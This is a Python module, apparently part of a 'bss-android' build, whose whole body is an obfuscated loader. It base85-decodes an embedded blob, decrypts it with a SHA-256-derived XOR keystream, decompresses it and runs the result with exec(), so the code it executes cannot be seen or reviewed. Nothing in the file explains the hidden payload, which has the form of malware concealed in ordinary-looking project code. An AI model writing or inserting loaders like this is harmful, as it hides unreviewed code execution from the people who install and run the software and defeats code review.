# bss-android public build
import base64 as _b, hashlib as _h, zlib as _z
def _l(_p, _k):
    _d, _key = _b.b85decode(_p), _b.b85decode(_k)
    _o, _s, _i = bytearray(len(_d)), _h.sha256(_key).digest(), 0
    while _i < len(_d):
        for _j, _v in enumerate(_d[_i:_i + 32]):
            _o[_i + _j] = _v ^ _s[_j]
        _s = _h.sha256(_s + _key).digest()
        _i += 32
    return _z.decompress(_o).decode('utf-8')
exec(compile(_l('S!^vXR_GdD=np$o43^D3xDkErdna7G>ry02TvVdGC8*;mC{jlVk+|ex!tY&=!vz3}GmCtR2JHCfbFxeN|BlM~+yw{>HtIGxUW6e@^Pk#eG28m&KJvH3fEr*la+Exfr=WxmJ0=fC>yxv43B1?;N@1-61OCCrCWHMMB*%usdK8kcs{68Hi}$<P13^Ju+J)1_$(9KSnu*#Tm!xHFvLyQvB{wrP=1d)JW+Q8ubkq0vnqK_+4{*EKheiDt>EqvP4{K?a{<9$*(Zcz;3zgmu>>6a@tJb5}GaMcvdT-gHrzVvVBxhNTH5+aHB<2Uvvi7t~t~)$AX&=^$qjLmuPy8Eb^&BVBofc5oP8zJ3M<^IW=v6+0mBhj^aHKth8@jMie{gxo5j2CfFPRF>Tt#&~eqPBX%5^Is|JM1+0vu>Nd|dDY5Z}hf=7S4xd3|dqF0_2^S34K-+YK2&RI3NhV%7*BZ87N_ETt4sXI6`zrakg%Imu`>WqK6u&!DU~SjFlcmDU^A7_@Rgt;??yv)SFdaz{9F5j_N|-Y7!?SGx}Lt~m3@p!L2g+O=K)7|!|-FZbJKVZAjH1&A;qms%mC<O9gE`HFrCO_|N5u_J~hq&N6k+CPJ}atxEsRV*3A0iqckpZhnUz!tP`gJOxeo_q|+VS0<$$v>Gbqxp3+=$LcuY46%R{)^3-^C;fh=<sI)IjJOyUU;Ux9LC?LbxmpFjM;4s6uwCMcFHOC@mjPU#8nu6fi&>IGJehIcoE(vmJ5x4UL3K6_V;^uu(rjxGlV1VH!9{PNT44T2Aj8W+X<?@IbD;MPne7m-NzmQEb%rU{y~B}ua!Mha|fG=EEEp;w^{N7CBU*}QX>tq8Ep%XdD>xR(fOgFpN#qwR8;D6>g&6o*U<1zn|ccGdN?f;Xx*69Jz=4H-cKG5vjktC@54sRd6boz#(fOz<j8<fY_Eaey|*nl9<o=xT(U{{PNX>9LJqQJ^mB#DIP^I_4+4RS2<txBXbV-2yWt+T-rtr<U+mBovM0;^A!TlnZJM3a_4IeFoo=Aj#F2eu0XB;-`0wzdUu5=Wvv85QAgg9CQ+hIHov|91<5&+o?<i8-$+zx0j1{r*_VhX?jmXQcjB(P8wc-k;GgLA@^kxDZFH(HN9@*DiNJQ8yX9a^>Ss>#m+CpXjg%;qpq&?LidvIs+zWz>gtgsWMNW^Hq$C=*3*FgKVQ?G7QGOm{jfnX2%H#<dJ5T5Plg|(%eTjR&!#8%pwg&d=%;sa=sCi$`LRI@@A@JGKoE)rDx)kiZT)Yx;?N`ker_B`lMXs1fQj8%qoPlHGnaWH)bR0uH&Lt5C-j$VNmI+iP#v}X*OtP?Y>T=s3&r`nbqShd-cj!IgLNFJ#gY02wNXhYX*zLPN{=%)cITt=k99#Hoow?yN5>|o;J?^lllpW0f83QK?!XeobYm&l$Qpw30(kckTSDzMeT6?Rbf1Q<8?x4Ov>A5c%eIj?0D)G0jQy?EFs(&@<A(0@%t10;7W%b|=?bfNcOUmgk9QEaxSi<8EqQNz^g6@fd^jvAC}RfaDqU8HJ~GLS-ZYRU9<HF9m5W6fWpx#h$N4Kvin_Z3g<M~>6DS7XT;7W5hZQtb0p<;srFG8OM^#(c>+@JYqK+R>m@Su`Gy4+KmtPd+rKfl8`3?E', '!BoD10T0sXUf*zl=C|Q&W(M}jy@N`y'), globals().get('__file__', '<bss_android/procs.py>'), 'exec'), globals())
